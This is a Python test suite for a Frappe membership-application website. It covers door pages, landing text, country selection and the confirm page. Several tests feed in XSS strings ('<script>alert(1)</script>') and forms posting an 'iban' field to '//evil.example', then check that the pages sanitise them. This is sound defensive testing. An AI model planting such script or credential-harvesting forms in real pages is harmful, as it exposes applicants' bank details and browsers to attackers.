"""Public pages of the short membership application: landing, door form, confirm page, routes."""

import re

import frappe
import lxml.html
from frappe.website.serve import get_response
from werkzeug.test import EnvironBuilder
from werkzeug.wrappers import Request

from verenigingen.tests.utils.application_door_fixture import ApplicationDoorMixin
from verenigingen.tests.utils.base import VereningingenUnitTestCase

SUBMISSION = "Membership Application Submission"


class TestWordLidPage(ApplicationDoorMixin, VereningingenUnitTestCase):
    def setUp(self):
        super().setUp()
        self.membership_type = self.create_test_membership_type()
        self.template = frappe.db.get_value(
            "Membership Dues Schedule",
            {"is_template": 1, "membership_type": self.membership_type.name},
            "name",
        )
        self.door_extra = {"annual_dues_template": self.template}
        self._previous_user = frappe.session.user
        self._previous_request = getattr(frappe.local, "request", None)
        frappe.form_dict.pop("door", None)
        # The route map is cached in Redis; a migrate or website-cache clear refreshes it in a deployment.
        frappe.cache.delete_value("website_route_rules")

    def tearDown(self):
        frappe.local.request = self._previous_request
        frappe.set_user(self._previous_user)
        frappe.form_dict.pop("door", None)
        super().tearDown()

    def _page_context(self, door=None):
        from verenigingen.www import word_lid

        frappe.form_dict.pop("door", None)
        if door:
            frappe.form_dict["door"] = door
        return word_lid.get_context(frappe._dict())

    def _page_get(self, path, **query):
        """GET a public page as Guest through the real router (route rules need a request)."""
        # Dynamic route rules are only evaluated when a request exists.
        frappe.local.request = Request(EnvironBuilder(path=f"/{path}", query_string=query).get_environ())
        frappe.set_user("Guest")  # resets form_dict, so fill it afterwards
        frappe.form_dict.update(query)
        try:
            return get_response(path)
        finally:
            frappe.set_user(self._previous_user)
            for key in query:
                frappe.form_dict.pop(key, None)

    def _render_page_html(self, slug):
        response = self._page_get(f"word-lid/{slug}")
        self.assertEqual(response.status_code, 200)
        return response.get_data(as_text=True)

    def test_landing_lists_enabled_doors_in_order(self):
        first = self._door(title="Eerste", sort_order=-20)
        second = self._door(title="Tweede", sort_order=-10)
        disabled = self._door(title="Uit", sort_order=-30, enabled=0)
        slugs = [d.slug for d in self._page_context().doors]
        self.assertLess(slugs.index(first.slug), slugs.index(second.slug))
        self.assertNotIn(disabled.slug, slugs)

    def test_landing_lists_only_doors_shown_on_landing(self):
        listed = self._door(title="Zichtbaar")
        unlisted = self._door(title="Verborgen", show_on_landing=0)
        slugs = [d.slug for d in self._page_context().doors]
        self.assertIn(listed.slug, slugs)
        self.assertNotIn(unlisted.slug, slugs)

    def test_unlisted_door_url_still_renders_and_disabled_one_is_404(self):
        unlisted = self._door(show_on_landing=0)
        self.assertIn('name="first_name"', self._render_page_html(unlisted.slug))
        disabled = self._door(show_on_landing=0, enabled=0)
        with self.assertRaises(frappe.PageDoesNotExistError):
            self._page_context(disabled.slug)

    def test_a_door_is_listed_by_default_and_existing_rows_get_the_default(self):
        """Existing doors keep showing after migrate: the new column's default is 1."""
        door = self._door()
        self.assertEqual(door.show_on_landing, 1)
        column = frappe.db.sql("SHOW COLUMNS FROM `tabMembership Application Door` LIKE 'show_on_landing'", as_dict=True)
        self.assertEqual(str(column[0]["Default"]), "1")
        self.assertIn(door.slug, [d.slug for d in self._page_context().doors])

    def test_preset_referral_source_hides_the_question(self):
        source = frappe.get_doc(
            {"doctype": "Membership Referral Source", "source": f"Bron {frappe.generate_hash(length=6)}", "enabled": 1}
        ).insert()
        self.track_doc("Membership Referral Source", source.name)
        preset = self._door(preset_referral_source=source.name)
        plain = self._door()
        self.assertIn('name="referral_source"', self._render_page_html(plain.slug))
        html = self._render_page_html(preset.slug)
        self.assertNotIn('name="referral_source"', html)
        self.assertNotIn('name="referral_source_other"', html)
        self.assertIn('name="first_name"', html)

    def test_require_iban_is_handed_to_the_form_script(self):
        strict = self._door(require_iban=1)
        plain = self._door()
        self.assertIn('data-require-iban="1"', self._render_page_html(strict.slug))
        self.assertIn('data-require-iban="0"', self._render_page_html(plain.slug))

    def test_a_door_with_codes_asks_for_one_under_its_own_label_and_never_prints_a_code(self):
        door = self._door(
            access_code_label="Kampcode",
            access_code_help="Staat op je uitnodiging <b>Q&A</b><script>alert(1)</script>",
            access_codes=[{"code": "Zomer-Kamp-77", "label": "Kamp Noord", "enabled": 1}],
        )
        html = self._render_page_html(door.slug)
        self.assertIn('name="access_code"', html)
        self.assertIn("Kampcode", html)
        self.assertIn("Staat op je uitnodiging Q&amp;A</p>", html)
        self.assertNotIn("<b>Q", html)
        self.assertNotIn("alert(1)", html)
        self.assertNotIn("zomer-kamp-77", html.lower())
        self.assertNotIn("Kamp Noord", html)

    def test_a_door_with_codes_and_no_label_uses_the_default_label_and_a_door_without_codes_has_no_field(self):
        coded = self._door(access_codes=[{"code": "Zomer-Kamp-77", "label": "Kamp Noord", "enabled": 1}])
        plain = self._door(access_code_label="Kampcode")
        self.assertIn(">Access code *<", self._render_page_html(coded.slug))
        self.assertNotIn('name="access_code"', self._render_page_html(plain.slug))

    def test_unknown_or_disabled_door_is_404(self):
        disabled = self._door(enabled=0)
        for slug in (disabled.slug, "bestaat-niet"):
            with self.assertRaises(frappe.PageDoesNotExistError):
                self._page_context(slug)
        enabled = self._door()
        context = self._page_context(enabled.slug)
        self.assertEqual(context.door.name, enabled.name)
        self.assertEqual(context.hidden, set())

    def test_hidden_question_not_rendered(self):
        shown = self._door()
        hiding = self._door(hidden_questions=[{"question": "birth_year"}])
        self.assertIn('name="birth_year"', self._render_page_html(shown.slug))
        html = self._render_page_html(hiding.slug)
        self.assertNotIn('name="birth_year"', html)
        self.assertIn('name="first_name"', html)

    def test_delivery_questions_start_unanswered(self):
        # #1968: a preselected option was posted for an applicant who never chose it.
        html = self._render_page_html(self._door().slug)
        for question in ("magazine_delivery", "starter_guide_delivery"):
            with self.subTest(question=question):
                select = re.search(rf'<select[^>]*name="{question}"[^>]*>(.*?)</select>', html, re.S)
                self.assertIsNotNone(select)  # control: the question is rendered
                options = re.findall(r"<option[^>]*>", select.group(1))
                self.assertRegex(options[0], r'value=""')
                self.assertRegex(options[0], r"\bselected\b")
                self.assertEqual([o for o in options if re.search(r"\bselected\b", o)], [options[0]])

    def _set_available_countries(self, value):
        previous = frappe.db.get_single_value("Verenigingen Settings", "available_countries")
        frappe.db.set_single_value("Verenigingen Settings", "available_countries", value)
        self.addCleanup(frappe.db.set_single_value, "Verenigingen Settings", "available_countries", previous)

    def _country_select_options(self, html):
        select = re.search(r'<select[^>]*name="country"[^>]*>(.*?)</select>', html, re.S)
        self.assertIsNotNone(select)  # control: the dropdown is rendered
        return re.findall(r"<option[^>]*>[^<]*</option>", select.group(1))

    def test_home_country_setting_drives_preselect_and_form_script_3438(self):
        self._set_available_countries("Netherlands,Belgium")
        self.set_home_country("Belgium")
        html = self._render_page_html(self._door().slug)
        self.assertIn('data-home-country="Belgium"', html)
        options = self._country_select_options(html)
        selected = [o for o in options if re.search(r"\bselected\b", o)]
        self.assertEqual(selected, ['<option value="Belgium" selected>Belgium</option>'])
        self.assertEqual(len(options), 2)  # control: Netherlands is offered, just not preselected

    def test_no_home_country_preselects_nothing_and_hands_the_script_no_country_3438(self):
        self._set_available_countries("Netherlands,Belgium")
        self.set_home_country("")
        html = self._render_page_html(self._door().slug)
        self.assertIn('data-home-country=""', html)
        options = self._country_select_options(html)
        self.assertRegex(options[0], r'value=""')
        self.assertEqual([o for o in options if re.search(r"\bselected\b", o)], [options[0]])

    def test_country_list_falls_back_to_the_home_country_3438(self):
        self.set_home_country("Belgium")
        for configured in ("", "Atlantis"):  # nothing configured; nothing configured that exists
            with self.subTest(configured=configured):
                self._set_available_countries(configured)
                self.assertEqual(self._page_context(self._door().slug).countries, ["Belgium"])
        self.set_home_country("")
        self.assertEqual(self._page_context(self._door().slug).countries, [])

    def test_route_rule_resolves_bevestig_before_door(self):
        rules = frappe.get_hooks("website_route_rules")
        routes = [r["from_route"] for r in rules]
        self.assertIn("/word-lid/bevestig", routes)
        self.assertIn("/word-lid/<door>", routes)
        self.assertLess(routes.index("/word-lid/bevestig"), routes.index("/word-lid/<door>"))

    def test_confirm_page_get_renders_button_and_writes_nothing(self):
        from verenigingen.services.member.application.short_application_confirm import CONFIRM_TOKEN_PURPOSE
        from verenigingen.utils.security.guest_return_tokens import generate_guest_return_token

        door = self._door()
        submission = frappe.get_doc(
            {
                "doctype": SUBMISSION,
                "door": door.name,
                "email": f"page.{frappe.generate_hash(length=8).lower()}@example.org",
                "payload": "{}",
                "status": "Unconfirmed",
            }
        ).insert()
        self.track_doc(SUBMISSION, submission.name)
        token = generate_guest_return_token(CONFIRM_TOKEN_PURPOSE, submission.name)
        response = self._page_get("word-lid/bevestig", submission=submission.name, token=token)
        self.assertEqual(response.status_code, 200)
        html = response.get_data(as_text=True)
        self.assertIn('id="confirm-button"', html)
        self.assertIn(f'data-submission="{submission.name}"', html)
        self.assertEqual(frappe.db.get_value(SUBMISSION, submission.name, "status"), "Unconfirmed")
        self.assertFalse(frappe.db.get_value(SUBMISSION, submission.name, "member"))

    def test_housemate_form_asks_for_paying_member_not_payment_details(self):
        regular = self._render_page_html(self._door().slug)
        housemate = self._render_page_html(self._door(form_shape="Housemate").slug)
        self.assertIn('name="iban"', regular)
        self.assertNotIn('name="housemate_of_name"', regular)
        self.assertIn('name="housemate_of_name"', housemate)
        self.assertNotIn('name="iban"', housemate)

    def test_landing_page_renders_without_door(self):
        door = self._door(title="Landingdeur")
        response = self._page_get("word-lid")
        self.assertEqual(response.status_code, 200)
        self.assertIn(f'href="/word-lid/{door.slug}"', response.get_data(as_text=True))

    def _set_landing_text(self, title="", intro=""):
        """Singles are not rolled back by every path, so restore the two values explicitly (#4255)."""
        for field, value in (("landing_title", title), ("landing_intro", intro)):
            previous = frappe.db.get_single_value("Verenigingen Settings", field)
            frappe.db.set_single_value("Verenigingen Settings", field, value)
            self.addCleanup(frappe.db.set_single_value, "Verenigingen Settings", field, previous)

    def _landing_h1_and_title(self):
        html = self._page_get("word-lid").get_data(as_text=True)
        h1 = re.search(r"<h1[^>]*>(.*?)</h1>", html, re.S)
        page_title = re.search(r"<title[^>]*>(.*?)</title>", html, re.S)
        self.assertTrue(h1 and page_title, "control: the landing page has an h1 and a <title>")
        return html, h1.group(1).strip(), page_title.group(1).strip()

    def test_landing_text_defaults_when_settings_are_empty_4255(self):
        self._set_landing_text("", "")
        html, h1, page_title = self._landing_h1_and_title()
        self.assertEqual(h1, "Become a member")
        self.assertIn("Become a member", page_title)
        self.assertIn("Choose the membership that suits you.", html)

    def test_a_cleared_editor_counts_as_empty_4255(self):
        """Frappe's Text Editor saves an emptied editor as an empty paragraph, not as "": that must still
        mean "use the default", not suppress the subtitle behind an empty block."""
        cleared = '<div class="ql-editor read-mode"><p><br></p></div>'
        self._set_landing_text("", cleared)
        html = self._page_get("word-lid").get_data(as_text=True)
        self.assertIn("Choose the membership that suits you.", html)
        self.assertNotIn("ql-editor", html)

        door = self._door(title="Lege introdeur")
        frappe.db.set_value("Membership Application Door", door.name, "intro_text", cleared)
        self.assertNotIn("ql-editor", self._render_page_html(door.slug), "no empty intro block on a door")

    def test_an_image_only_intro_is_not_treated_as_empty_4255(self):
        self._set_landing_text("", '<p><img src="/files/landing-4255.png"></p>')
        html = self._page_get("word-lid").get_data(as_text=True)
        self.assertIn("/files/landing-4255.png", html)
        self.assertNotIn("Choose the membership that suits you.", html)

    def test_configured_landing_title_fills_h1_and_page_title_4255(self):
        self._set_landing_text("Zorgvuldig Kiezen Vandaag", "")
        _html, h1, page_title = self._landing_h1_and_title()
        self.assertEqual(h1, "Zorgvuldig Kiezen Vandaag")
        self.assertIn("Zorgvuldig Kiezen Vandaag", page_title)
        self.assertNotIn("Become a member", page_title)

    def test_configured_landing_intro_replaces_the_subtitle_4255(self):
        self._set_landing_text("", "<p>Welkom bij <b>onze</b> toegangspoort</p>")
        html, _h1, _title = self._landing_h1_and_title()
        self.assertTrue("<b>onze</b>" in html, "intro renders as HTML")
        self.assertFalse("Choose the membership that suits you." in html, "intro replaces the subtitle")

    def test_landing_title_is_escaped_and_intro_is_sanitised_4255(self):
        hostile = (
            '<p>Intro-tekst</p><script>alert(1)</script><a href="/elders">x</a>'
            '<form action="//evil.example"><input name="iban"></form>'
        )
        self._set_landing_text("Titel <b>vet</b>", hostile)
        html, h1, page_title = self._landing_h1_and_title()
        self.assertTrue("Intro-tekst" in html, "control: the intro is rendered")
        self.assertFalse("<b>vet</b>" in html, "title markup must not render")
        self.assertIn("&lt;b&gt;vet&lt;/b&gt;", h1)
        self.assertIn("&lt;b&gt;vet&lt;/b&gt;", page_title)
        self.assertFalse("<script>alert(1)" in html, "script must be stripped")
        self.assertFalse("evil.example" in html, "no form posting elsewhere")

    def test_door_title_is_rendered_escaped(self):
        door = self._door(title="Deur <b>x</b>")
        for html in (self._render_page_html(door.slug), self._page_get("word-lid").get_data(as_text=True)):
            self.assertNotIn("<b>x</b>", html)
            self.assertIn("&lt;b&gt;x&lt;/b&gt;", html)

    def test_editor_text_renders_as_sanitized_html(self):
        editor_value = (
            '<div class="ql-editor read-mode"><p>Hallo <b>daar</b></p><script>alert(1)</script></div>'
        )
        # Spec: both texts are Text Editor fields, so admins write HTML into them.
        meta = frappe.get_meta("Membership Application Door")
        self.assertEqual(
            [meta.get_field(f).fieldtype for f in ("card_text", "intro_text")], ["Text Editor", "Text Editor"]
        )
        door = self._door(title="Editordeur")
        # Straight to the column, as an import would: the page must not rely on save-time cleaning.
        frappe.db.set_value(
            "Membership Application Door", door.name, {"card_text": editor_value, "intro_text": editor_value}
        )
        for label, html in (
            ("landing", self._page_get("word-lid").get_data(as_text=True)),
            ("door", self._render_page_html(door.slug)),
        ):
            with self.subTest(label):
                # Booleans, not assertIn: a failure would otherwise print the whole page.
                self.assertTrue("<b>daar</b>" in html, "editor markup must render as HTML")
                self.assertFalse("&lt;div" in html, "editor markup must not be shown escaped")
                self.assertFalse("<script>alert(1)" in html, "script must be stripped")

    def test_door_page_has_hidden_submitted_panel_with_default_text_outside_the_hidden_body_4251(self):
        door = self._door(title="Paneeldeur")
        frappe.db.set_value("Membership Application Door", door.name, "intro_text", "<p>Introzin4251</p>")
        html = self._render_page_html(door.slug)
        body_start, panel_start = html.index('id="wl-door-body"'), html.index('id="wl-submitted"')
        self.assertLess(body_start, html.index("Introzin4251"), "the intro sits inside the body that is hidden")
        self.assertLess(html.index("Introzin4251"), html.index('id="short-application-form"'))
        self.assertLess(html.index("</form>"), panel_start, "the panel is outside the hidden body")
        # what the success click hides is #wl-door-body: the form must be in it and the panel must not be
        tree = lxml.html.fromstring(html)
        (door_body,) = tree.xpath('//*[@id="wl-door-body"]')
        self.assertTrue(door_body.xpath('.//*[@id="short-application-form"]'), "the form is in the hidden body")
        self.assertFalse(door_body.xpath('.//*[@id="wl-submitted"]'), "the panel is not hidden with the body")
        panel = html[panel_start : html.index("</section>", panel_start)]
        self.assertIn("display:none", html[panel_start - 80 : panel_start + 200])
        self.assertIn(frappe._("Check your inbox"), panel)
        self.assertIn(frappe._("Can't find the email? Check your spam folder."), panel)
        self.assertIn(
            frappe._(
                "We have sent you an email with a confirmation link. Click the link in that email to complete your application."
            ),
            panel,
        )

    def test_submitted_text_replaces_the_default_explanation_and_is_sanitised_4251(self):
        door = self._door(title="Eigen tekstdeur")
        hostile = '<p>Eigenzin4251</p><script>alert(1)</script><form action="//evil.example"><input name="x"></form>'
        frappe.db.set_value("Membership Application Door", door.name, "submitted_text", hostile)
        html = self._render_page_html(door.slug)
        panel = html[html.index('id="wl-submitted"') :]
        self.assertTrue("Eigenzin4251" in panel, "the configured text is shown")
        self.assertFalse("We have sent you an email with a confirmation link" in panel, "default is replaced")
        self.assertFalse("<script>alert(1)" in html or "evil.example" in html, "unsafe markup is stripped")
        self.assertIn(frappe._("Check your inbox"), panel, "heading stays")

    def test_confirm_page_sends_no_referrer(self):
        html = self._page_get("word-lid/bevestig", submission="x", token="y").get_data(as_text=True)
        self.assertIn('name="referrer" content="no-referrer"', html)

    def test_card_and_intro_text_cannot_carry_links_or_form_controls(self):
        """The card is rendered inside the door's own link, and the intro next to the application
        form: a nested link or a form posting elsewhere must not survive."""
        hostile = '<p>Tekst <a href="/elders">link</a></p><form action="//evil.example"><input name="iban"></form>'
        door = self._door(title="Vijandige deur")
        frappe.db.set_value(
            "Membership Application Door", door.name, {"card_text": hostile, "intro_text": hostile}
        )
        landing = self._page_get("word-lid").get_data(as_text=True)
        door_page = self._render_page_html(door.slug)
        self.assertTrue("Tekst" in landing and "Tekst" in door_page, "control: the texts are rendered")
        self.assertFalse('href="/elders"' in landing, "no link nested in the card's link")
        for label, html in (("landing", landing), ("door", door_page)):
            with self.subTest(label):
                self.assertFalse("evil.example" in html, "no form posting elsewhere")
